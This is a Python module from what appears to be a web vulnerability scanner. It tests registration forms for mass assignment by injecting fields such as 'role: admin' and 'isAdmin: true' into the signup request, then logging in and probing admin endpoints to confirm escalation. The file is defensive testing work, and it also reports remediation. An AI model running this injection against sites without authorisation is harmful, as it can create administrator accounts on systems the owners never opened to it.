"""Mass assignment at registration: intercepts the actual registration
request a normal account-creation attempt sends, and merges in
privilege-looking fields (`role: admin`, `isAdmin: true`, ...) that the
registration *form* never exposes — then checks whether the account that
gets created really ends up with elevated access, not just whether the
server accepted the extra fields without complaint.

Still creates at most one real account — the same footprint
account_creation.py already accepts (see its module docstring for why
that stays narrow) — by injecting the extra fields into the SAME
registration request via Playwright request interception, rather than
attempting a second registration.

Two outcomes, in order of how strong the proof is:
1. **Confirmed**: registration succeeded with the injected fields, and a
   subsequent login with that account's own credentials reaches an admin/
   management endpoint an anonymous visitor can't — real, observed
   privilege escalation.
2. **Needs manual verification**: registration succeeded with the injected
   fields and the server's own response echoes one of them back (e.g. the
   response body contains `"role":"admin"`), but no login form was
   available to confirm real elevated access.

The login-and-probe step never touches the shared ScanContext's own
session (`ctx.client`/`ctx.authenticated`): it runs in the same concurrent
stage as scanners like idor.py/bfla.py, which rely on those meaning *the*
configured authenticated session, not whatever account this scanner just
created. It uses its own browser context and its own throwaway httpx
client instead — see core/auth.py's `login_with_browser`, written
specifically to support this.

Requires `--active-forms`, same as every other scanner that submits POST
forms in this tool.
"""

from __future__ import annotations

import json
import uuid
from urllib.parse import parse_qsl, urlencode

import httpx
from playwright.async_api import async_playwright

from cyberlens.core.admin_candidates import looks_like_real_access, select_admin_candidates
from cyberlens.core.auth import login_with_browser, looks_like_login_form
from cyberlens.core.cvss import severity_from_score
from cyberlens.core.form_interaction import (
    field_selector,
    find_submit_control,
    looks_successful,
    synthetic_value,
)
from cyberlens.core.models import Finding, PassedControl
from cyberlens.core.patterns import mask
from cyberlens.scanners.account_creation import (
    REGISTRATION_ERROR_MARKERS,
    REGISTRATION_SUCCESS_MARKERS,
    has_captcha_markers,
    looks_like_registration_form,
)
from cyberlens.scanners.base import BaseScanner, ScanContext, ScannerOutput

_NAV_TIMEOUT_MS = 25_000
_ACTION_TIMEOUT_MS = 3_000
_SUBMIT_SETTLE_TIMEOUT_MS = 5_000
_MAX_ESCALATION_CANDIDATES = 21
_TIMEOUT_SECONDS = 10.0

_ELEVATION_FIELDS = {
    "role": "admin",
    "isAdmin": True,
    "is_admin": True,
    "admin": True,
    "accountType": "admin",
    "account_type": "admin",
    "permissions": "admin",
    "scope": "admin",
}


class MassAssignmentScanner(BaseScanner):
    name = "mass_assignment"

    async def run(self, ctx: ScanContext) -> ScannerOutput:
        output = ScannerOutput()

        candidate = next(
            (f for f in ctx.discovered_forms if looks_like_registration_form(f)),
            None,
        )
        if candidate is None:
            output.passed_controls.append(
                PassedControl(
                    label="No registration form discovered to test for mass assignment",
                    detail="No form matching signup/registration heuristics was found among "
                    "the crawled pages.",
                    scanner=self.name,
                )
            )
            return output

        if not ctx.active_forms:
            output.passed_controls.append(
                PassedControl(
                    label="Registration form found; mass assignment not tested",
                    detail=f"A candidate registration form was found at {candidate.page_url}, "
                    "but --active-forms was not enabled, so no account-creation attempt "
                    "was made.",
                    scanner=self.name,
                )
            )
            return output

        try:
            async with async_playwright() as pw:
                try:
                    browser = await pw.chromium.launch(headless=True)
                except Exception as exc:
                    output.passed_controls.append(
                        PassedControl(
                            label="Mass assignment attempt skipped (no browser available)",
                            detail=f"A candidate registration form was found at "
                            f"{candidate.page_url}, but no Playwright browser could be "
                            f"launched: {exc}",
                            scanner=self.name,
                        )
                    )
                    return output

                try:
                    finding, control = await self._attempt(ctx, browser, candidate)
                finally:
                    await browser.close()
        except Exception as exc:
            output.passed_controls.append(
                PassedControl(
                    label="Mass assignment attempt failed",
                    detail=f"Interacting with {candidate.page_url} raised an unexpected "
                    f"error: {exc!r}",
                    scanner=self.name,
                )
            )
            return output

        if finding is not None:
            output.findings.append(finding)
        else:
            output.passed_controls.append(control)
        return output

    async def _attempt(
        self, ctx: ScanContext, browser, candidate
    ) -> tuple[Finding | None, PassedControl | None]:
        context = await browser.new_context(ignore_https_errors=True)
        try:
            page = await context.new_page()
            await page.goto(candidate.page_url, timeout=_NAV_TIMEOUT_MS, wait_until="load")

            if has_captcha_markers(await page.content()):
                return None, PassedControl(
                    label="CAPTCHA protection present on registration form",
                    detail=f"The registration form at {candidate.page_url} includes a "
                    "CAPTCHA widget; no mass-assignment attempt was made.",
                    scanner=self.name,
                )

            run_id = uuid.uuid4().hex[:10]
            marker = f"cyberlens-test-{run_id}"

            captured_responses: list = []
            page.on(
                "response",
                lambda resp: captured_responses.append(resp)
                if resp.request.method in ("POST", "PUT", "PATCH")
                else None,
            )
            await context.route("**/*", lambda route: self._route_handler(route, marker))

            filled_fields: dict[str, str] = {}
            for field in candidate.fields:
                locator = page.locator(field_selector(field)).first
                try:
                    if await locator.count() == 0:
                        continue
                    value = synthetic_value(field.name, field.type, run_id)
                    if field.type in ("checkbox", "radio"):
                        await locator.check(timeout=_ACTION_TIMEOUT_MS)
                    else:
                        await locator.fill(value, timeout=_ACTION_TIMEOUT_MS)
                    filled_fields[field.name] = value
                except Exception:
                    continue

            if not filled_fields:
                return None, PassedControl(
                    label="Mass assignment attempt did not appear to succeed",
                    detail=f"None of the {len(candidate.fields)} detected field(s) on "
                    f"{candidate.page_url} could be filled in.",
                    scanner=self.name,
                )

            submit = await find_submit_control(page)
            if submit is None:
                return None, PassedControl(
                    label="Mass assignment attempt did not appear to succeed",
                    detail=f"No submit-like button was found on {candidate.page_url}.",
                    scanner=self.name,
                )

            original_url = page.url
            try:
                await submit.click(timeout=_ACTION_TIMEOUT_MS)
            except Exception:
                pass
            try:
                await page.wait_for_load_state("networkidle", timeout=_SUBMIT_SETTLE_TIMEOUT_MS)
            except Exception:
                pass

            final_html = await page.content()
            final_url = page.url

            if not looks_successful(
                final_html, final_url, original_url, REGISTRATION_ERROR_MARKERS, REGISTRATION_SUCCESS_MARKERS
            ):
                return None, PassedControl(
                    label="Mass assignment attempt did not appear to succeed",
                    detail=f"Filled in and submitted the registration form at "
                    f"{candidate.page_url} with elevated fields injected into the request; "
                    "the result did not match registration-success indicators.",
                    scanner=self.name,
                )

            echoed_field = await self._find_echoed_elevation_field(captured_responses, marker)

            email = filled_fields.get("email") or next(
                (v for k, v in filled_fields.items() if "user" in k.lower() and "pass" not in k.lower()),
                None,
            )
            password = next(
                (v for k, v in filled_fields.items() if "pass" in k.lower()), None
            )

            escalation_url = None
            if email and password:
                escalation_url = await self._prove_escalation(ctx, browser, email, password)

            if escalation_url:
                login_candidate = next(
                    (f for f in ctx.discovered_forms if looks_like_login_form(f)), None
                )
                return (
                    self._confirmed_finding(
                        candidate, email, password, escalation_url, login_candidate
                    ),
                    None,
                )
            if echoed_field:
                return self._heuristic_finding(candidate, email, echoed_field), None

            return None, PassedControl(
                label="No mass assignment confirmed",
                detail=f"Registered successfully at {candidate.page_url} with privilege-looking "
                "fields injected into the request, but the server's response didn't echo any "
                "of them back, and no login form was available to confirm real elevated access.",
                scanner=self.name,
            )
        finally:
            await context.close()

    async def _route_handler(self, route, marker: str) -> None:
        request = route.request
        if request.method not in ("POST", "PUT", "PATCH"):
            await route.continue_()
            return

        post_data = request.post_data
        if post_data is None or marker not in post_data:
            await route.continue_()
            return

        content_type = request.headers.get("content-type", "")
        new_body = _inject_elevation_fields(post_data, content_type)
        if new_body is None:
            await route.continue_()
            return

        await route.continue_(post_data=new_body)

    async def _find_echoed_elevation_field(self, captured_responses: list, marker: str) -> str | None:
        for response in captured_responses:
            try:
                post_data = response.request.post_data
            except Exception:
                post_data = None
            if post_data is None or marker not in post_data:
                continue
            try:
                body = await response.text()
            except Exception:
                continue
            for key, value in _ELEVATION_FIELDS.items():
                if f'"{key}"' in body and str(value).lower() in body.lower():
                    return f"{key}={value}"
        return None

    async def _prove_escalation(self, ctx: ScanContext, browser, email: str, password: str) -> str | None:
        """Logs in as the just-registered account (via its own ctx-independent
        session, never the shared ctx.client) and checks whether it can reach an
        admin endpoint an anonymous visitor can't. Returns the endpoint URL if so,
        else None."""
        login_candidate = next((f for f in ctx.discovered_forms if looks_like_login_form(f)), None)
        if login_candidate is None:
            return None

        result = await login_with_browser(browser, login_candidate, email, password)
        if result is None:
            return None

        candidates = select_admin_candidates(ctx, _MAX_ESCALATION_CANDIDATES)
        if not candidates:
            return None

        cookie_header = "; ".join(f"{c['name']}={c['value']}" for c in result.cookies if "name" in c)
        headers = {}
        if result.bearer_token:
            headers["Authorization"] = f"Bearer {result.bearer_token}"

        async with httpx.AsyncClient(timeout=_TIMEOUT_SECONDS, follow_redirects=True) as client:
            for url in candidates:
                try:
                    anon_response = await client.get(url)
                except httpx.HTTPError:
                    continue
                if looks_like_real_access(anon_response):
                    continue

                request_headers = dict(headers)
                if cookie_header:
                    request_headers["Cookie"] = cookie_header
                try:
                    account_response = await client.get(url, headers=request_headers)
                except httpx.HTTPError:
                    continue
                if looks_like_real_access(account_response):
                    return url

        return None

    async def verify(self, ctx: ScanContext, finding: Finding) -> None:
        """Re-logs in with the already-created account's own credentials (never
        registering a second one — this tool creates at most one real account for
        this check, verification included) and re-checks the same admin endpoint.
        The heuristic (response-echo) finding is deliberately left unverified: it
        would require a second registration to re-probe, which this tool won't do."""
        info = finding.verify_context
        if not info or "email" not in info:
            return

        login_candidate = next((f for f in ctx.discovered_forms if looks_like_login_form(f)), None)
        if login_candidate is None:
            finding.verification_status = "error"
            finding.verification_note = "No login form is available for a re-probe."
            return

        try:
            async with async_playwright() as pw:
                try:
                    browser = await pw.chromium.launch(headless=True)
                except Exception as exc:
                    finding.verification_status = "error"
                    finding.verification_note = f"No Playwright browser could be launched: {exc}"
                    return
                try:
                    result = await login_with_browser(
                        browser, login_candidate, info["email"], info["password"]
                    )
                finally:
                    await browser.close()
        except Exception as exc:
            finding.verification_status = "error"
            finding.verification_note = f"Re-probe raised an unexpected error: {exc!r}"
            return

        if result is None:
            finding.verification_status = "not_reproduced"
            finding.verification_note = (
                "Could not log in again with the same account's credentials on an "
                "independent re-probe."
            )
            return

        cookie_header = "; ".join(f"{c['name']}={c['value']}" for c in result.cookies if "name" in c)
        headers = {}
        if result.bearer_token:
            headers["Authorization"] = f"Bearer {result.bearer_token}"
        if cookie_header:
            headers["Cookie"] = cookie_header

        async with httpx.AsyncClient(timeout=_TIMEOUT_SECONDS, follow_redirects=True) as client:
            try:
                anon_response = await client.get(info["escalation_url"])
                account_response = await client.get(info["escalation_url"], headers=headers)
            except httpx.HTTPError as exc:
                finding.verification_status = "error"
                finding.verification_note = f"Re-probe request failed: {exc!r}"
                return

        if not looks_like_real_access(anon_response) and looks_like_real_access(account_response):
            finding.verification_status = "reproduced"
            finding.verification_note = (
                "Logged in again with the same account and reached the same admin "
                "endpoint on an independent re-probe."
            )
        else:
            finding.verification_status = "not_reproduced"
            finding.verification_note = (
                "The anonymous-denied/account-granted pattern did NOT reproduce on a "
                "second, independent probe — access control may have changed, or this "
                "was a transient result. Still shown below for manual review, not "
                "dropped automatically."
            )

    def _confirmed_finding(
        self,
        candidate,
        email: str | None,
        password: str | None,
        escalation_url: str,
        login_candidate=None,
    ) -> Finding:
        score = 9.8
        poc_context = None
        if login_candidate is not None and email and password:
            poc_context = {
                "login_action": login_candidate.action or login_candidate.page_url,
                "login_method": login_candidate.method or "post",
                "login_fields": [
                    {"name": f.name, "type": f.type} for f in login_candidate.fields
                ],
                "email": email,
                "password": password,
                "escalation_url": escalation_url,
            }
        return Finding(
            verify_context={"email": email, "password": password, "escalation_url": escalation_url},
            poc_context=poc_context,
            id="mass-assignment-privilege-escalation-confirmed",
            title="Mass Assignment Grants Real Admin Access at Registration (Confirmed)",
            severity=severity_from_score(score),
            cvss_vector="AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:H",
            cvss_score=score,
            cwe="CWE-915",
            description=f"Registering at {candidate.page_url} with privilege-looking fields "
            f"({', '.join(_ELEVATION_FIELDS)}) merged into the request — fields the "
            "registration form itself never exposes — created an account that was then "
            f"able to reach {escalation_url}, an admin/management endpoint an anonymous "
            "visitor cannot reach.",
            evidence=f"Registered at {candidate.page_url} with {', '.join(f'{k}={v}' for k, v in _ELEVATION_FIELDS.items())} "
            f"injected into the request body. Logged in with the resulting account "
            f"({mask(email) if email else 'unknown email'}) and reached {escalation_url} — "
            "denied to an anonymous request, granted to this account.",
            impact="An attacker can self-register as an administrator with no invitation or "
            "approval at all, by sending fields the UI never shows but the backend still "
            "binds directly onto the new user record.",
            remediation="Bind only an explicit allow-list of fields from registration input "
            "onto the new user record server-side (never the whole request body/object); "
            "assign privilege/role fields exclusively through server-side logic that user "
            "input cannot reach.",
            affected_endpoint=escalation_url,
        )

    def _heuristic_finding(self, candidate, email: str | None, echoed_field: str) -> Finding:
        score = 6.5
        return Finding(
            id="mass-assignment-field-accepted",
            title="Registration Accepts Privilege-Looking Fields (Needs Manual Verification)",
            severity=severity_from_score(score),
            cvss_vector="AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:L/A:N",
            cvss_score=score,
            cwe="CWE-915",
            description=f"Registering at {candidate.page_url} with a privilege-looking field "
            f"({echoed_field}) merged into the request — a field the registration form "
            "itself never exposes — produced a response that echoed it back, suggesting "
            "the server bound it onto the new user record.",
            evidence=f"Registered at {candidate.page_url} with {echoed_field} injected into "
            f"the request body; the response body echoed it back. Account email: "
            f"{mask(email) if email else 'unknown'}.",
            impact="If this field actually controls privilege server-side, an attacker could "
            "self-register with elevated access. This is heuristic — no login form was "
            "available to confirm the account actually gained elevated access; manually "
            "verify before prioritizing remediation.",
            remediation="Bind only an explicit allow-list of fields from registration input "
            "onto the new user record server-side (never the whole request body/object).",
            affected_endpoint=candidate.page_url,
        )


def _inject_elevation_fields(post_data: str, content_type: str) -> str | None:
    if "json" in content_type.lower() or post_data.lstrip().startswith(("{", "[")):
        try:
            data = json.loads(post_data)
        except (json.JSONDecodeError, ValueError):
            return None
        if not isinstance(data, dict):
            return None
        data.update(_ELEVATION_FIELDS)
        return json.dumps(data)

    pairs = parse_qsl(post_data, keep_blank_values=True)
    if not pairs:
        return None
    pairs.extend((k, str(v).lower() if isinstance(v, bool) else str(v)) for k, v in _ELEVATION_FIELDS.items())
    return urlencode(pairs)
